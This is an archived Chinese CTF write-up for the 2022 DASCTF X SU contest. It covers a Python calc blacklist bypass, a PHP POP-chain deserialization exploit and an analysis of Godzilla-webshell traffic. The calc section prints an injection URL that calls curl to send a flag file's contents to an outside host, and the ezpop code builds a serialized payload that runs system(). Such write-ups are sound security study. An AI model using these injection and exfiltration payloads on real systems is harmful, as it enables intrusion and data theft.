---
title: 2022DASCTF X SU 三月春季挑战赛
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2022/04/2022dasctf-x-su-%E4%B8%89%E6%9C%88%E6%98%A5%E5%AD%A3%E6%8C%91%E6%88%98%E8%B5%9B
published_at: '2022-04-05'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- MISC
- Web
- WriteUP
summary: WriteUP 此博客为比赛时协作文档的整理，包括后期复现的一些修改，感谢一起打比赛的小伙伴们 比赛地址 ht…
license: 版权归原作者所有
content_hash: sha256:f2d52097fcec4b2788182ecc4d0d7059cd2c44943c7c5d9f2c74946a2868e959
---

> **原文标题**：2022DASCTF X SU 三月春季挑战赛
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2022/04/2022dasctf-x-su-%E4%B8%89%E6%9C%88%E6%98%A5%E5%AD%A3%E6%8C%91%E6%88%98%E8%B5%9B>
> **发布日期**：2022-04-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### WriteUP

此博客为比赛时协作文档的整理，包括后期复现的一些修改，感谢一起打比赛的小伙伴们

### 比赛地址

<https://buuoj.cn/match/matches/89>

### 起止时间

2022年3月26日 10:00 – 2022年3月26日 18:00

## WEB

---

### calc

---

题目主要绕过blacklist，执行python命令，提取flag
`()&`之类的都被过滤了，没有可用的文件读取手段
已知可执行指令exec，但过滤了()，可以直接`exec '指定语句'`，但是过滤了空格
最后发现可以访问外网，可以通过反引号绕过检测，并且通过#允许`eval()`执行
`123#ls`
然后可以使用curl把flag带出来

> <http://uuid4.node4.buuoj.cn:81/calc?num=1%23>`curl%09http://api.hz2016.com/?flag=\`cat%09Th1s*“

这里MTGG补充了个很重要的信息，关于#注释的运用
Unix

> 如果#号和字符紧贴着的话会被视为字符而不是注释符，加上反斜杠可以把#号转义为普通字符

Python

> 无论紧贴与否都视为注释，无法用反斜杠转义

所以很快想到了Payload

```
1#`rce`
```

## 另外一点 之后考虑外带，空格可以用%09绕过，反引号可以嵌套使用，记得加上转义

### ezpop

---

```php
a = new fin();
    }
}
class mix{
    public $m1;
    public function __construct(){
        $this->m1 = "?>=system('cat H0mvz850F.php');";
    }
    public function get_flag()
    {
        eval('#' . $this->m1);
    }
}
class fin{
    public $f1;//这里其实好像少了点什么
    public function __construct(){
        $this->f1 = array(new mix(), 'get_flag');
    }
}
$a = new fin();
$a->f1 = new what();
echo urlencode(serialize($a));
```

当前目录有个flag.php。但是是假的
可以读取到根目录下有个flag.sh
但是用SplFileObject只能读出一行来，应该是来执行的
好可爱的一道题，终于有简简单单的pop链了
`fin->(调用destruct)->what->(调用tostring）->fin->(调用run)->crow->(调用invoke)->fin->(调用call)->mix->(getflag)`
绕过井号：利用`` ?>php </code`标签绕过，也可以添加换行符`\n进行绕过 ``

去以后ls可以看到很多文件，本来想要去搞那个flag.sh，但是觉得可能是出题用的，所以cat / *然后看到了一个congratulations，是H0mvz850F.php文件，里面有注释掉的flag(所以直接cat /* 会被解析看不到)

## MISC

---

### 月圆之夜

---

![](./images/01.webp)

B站有一个月圆之夜的文字解码，是希腊语，英文语法
[我破译了神级彩蛋！这款游戏竟然藏了这么多剧情？《月圆之夜》究竟讲了什么故事？](https://www.bilibili.com/video/BV1rL4y1T7fb)

![](./images/02.webp)

翻译后:
> DASCTFWELCOMETOTHEFULLMOONNIGHT

FLAG格式：大写{小写}

---

### Au5t1n的秘密

---

一开始在扫描端口，扫了很久，在找管理页面：adm.jsp、Admin之类的
扫了个 robots.txt 出来

![](./images/03.webp)

扫完又开扫 `/e/` 路由
`/e/admin/` 是存在的，No.6244 可以关注一下
过滤器 http.response.code == 200
http.response.code == 302
都可以关注一下
扫描的是一个 CMS

![](./images/04.png)

最后发现是应该只筛选http
中间发现有上传后门

![](./images/05.png)

base64解密

![](./images/06.webp)

得到payload生成方式
发现是哥斯拉的马，采用的加密方式是异或，这里上传的是didi.php，因此在http处导出didi。
关在在于最后执行了一个gzencode($result,6)，因此在后面的恢复过程中必须加上这个。否则后面一大串都是乱码。
然后flag是在第2079的流里
偷[mumuzi大哥](https://blog.csdn.net/qq_42880719/article/details/123763744 "mumuzi大哥")一个代码

```php

```
